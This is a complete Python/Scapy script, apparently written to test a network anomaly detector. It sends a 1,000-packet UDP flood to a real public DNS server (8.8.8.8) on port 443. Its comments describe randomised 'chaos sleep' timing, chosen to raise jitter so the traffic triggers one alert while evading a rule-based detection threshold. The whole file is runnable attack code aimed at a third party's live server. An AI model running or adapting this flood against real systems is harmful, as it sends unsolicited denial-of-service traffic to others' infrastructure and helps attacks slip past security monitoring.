import sys
import time
import random
from scapy.all import IP, UDP, Raw, send

# --- CONFIGURATION ---
TARGET_IP = "8.8.8.8" 
TARGET_PORT = 443
PACKET_COUNT = 1000  # Enough to annoy AI, low enough to avoid "Extreme Volume"
PAYLOAD_SIZE = 1024

def suspicious_flood():
    print(f"[*] Starting 'Suspicious' Flood (Chaos UDP)...")
    print(f"    Target: {TARGET_IP}")
    print(f"    Goal:   High UDP (AI Alert) + High Jitter (Evade Robot Rule)")
    
    payload = "X" * PAYLOAD_SIZE
    packet = IP(dst=TARGET_IP)/UDP(dport=TARGET_PORT)/Raw(load=payload)
    
    count = 0
    
    try:
        for i in range(PACKET_COUNT):
            send(packet, verbose=0)
            count += 1
            print(f"   -> Packet {count}/{PACKET_COUNT}", end="\r")
            
            # --- THE FIX: CHAOS SLEEP ---
            # We need a WIDE range to create High Standard Deviation (Jitter).
            # Some packets are instant (0.001), some laggy (0.3).
            # This creates Jitter > 0.05, bypassing the Hard Rule.
            sleep_time = random.uniform(0.001, 0.3)
            time.sleep(sleep_time)

    except KeyboardInterrupt:
        pass
        
    print(f"\n[+] Activity Complete. Sent {count} packets.")

if __name__ == "__main__":
    suspicious_flood()